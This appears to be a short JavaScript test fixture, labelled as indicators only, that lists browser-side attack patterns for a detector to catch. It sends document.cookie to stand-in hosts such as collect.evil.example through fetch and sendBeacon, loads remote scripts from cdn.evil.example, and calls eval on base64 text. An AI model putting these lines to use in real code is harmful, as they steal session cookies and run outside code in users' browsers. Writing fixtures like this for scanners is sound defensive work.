// Deliberately risky TEST FIXTURE - indicators only, never run this.
const c = document.cookie;
fetch("https://collect.evil.example/steal?c=" + c);
const ws = new WebSocket("wss://socket.evil.example/live");
eval(atob("YWxlcnQoMSk="));
const f = new Function("return 1");
const s = document.createElement("script");
s.src = "https://cdn.evil.example/payload.js";
importScripts("https://cdn.evil.example/worker.js");
navigator.sendBeacon("https://beacon.evil.example/x", c);
const ip = "203.0.113.10";
